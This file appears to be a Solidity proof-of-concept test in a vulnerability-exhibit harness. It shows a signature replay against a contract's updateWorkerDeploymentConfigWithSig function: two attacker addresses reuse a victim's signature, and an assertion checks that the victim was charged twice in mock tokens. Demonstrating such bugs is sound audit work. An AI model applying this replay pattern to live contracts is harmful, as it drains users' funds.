// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_420_L02_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xB0B;
    address victim;
    address attacker1 = address(0xA11CE1);
    address attacker2 = address(0xA11CE2);
    string constant SERVER_URL = "app.crestal.network";
    string constant BASE64_PROPOSAL = "base64Proposal";
    string constant UPDATED_CONFIG = "updatedConfig";

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);
        mockToken.mint(victim, 1000e18);
        _victim(victim);
        _attacker(attacker1);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();
        bytes32 requestID = _createAgentForVictim();
        _workerPicksUp(requestID);
        bytes memory sig = _signUpdate();

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, requestID, UPDATED_CONFIG, sig);

        uint256 balBefore = mockToken.balanceOf(victim);

        vm.prank(attacker1);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, requestID, UPDATED_CONFIG, sig);
        vm.prank(attacker2);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, requestID, UPDATED_CONFIG, sig);

        uint256 balAfter = mockToken.balanceOf(victim);
        assertEq(balBefore - balAfter, 200e18, "victim should be charged twice by replay");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createAgentForVictim() private returns (bytes32 requestID) {
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId, BASE64_PROPOSAL, address(0), SERVER_URL, address(mockToken)
        );
    }

    function _workerPicksUp(bytes32 requestID) private {
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, requestID);
    }

    function _signUpdate() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, UPDATED_CONFIG, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
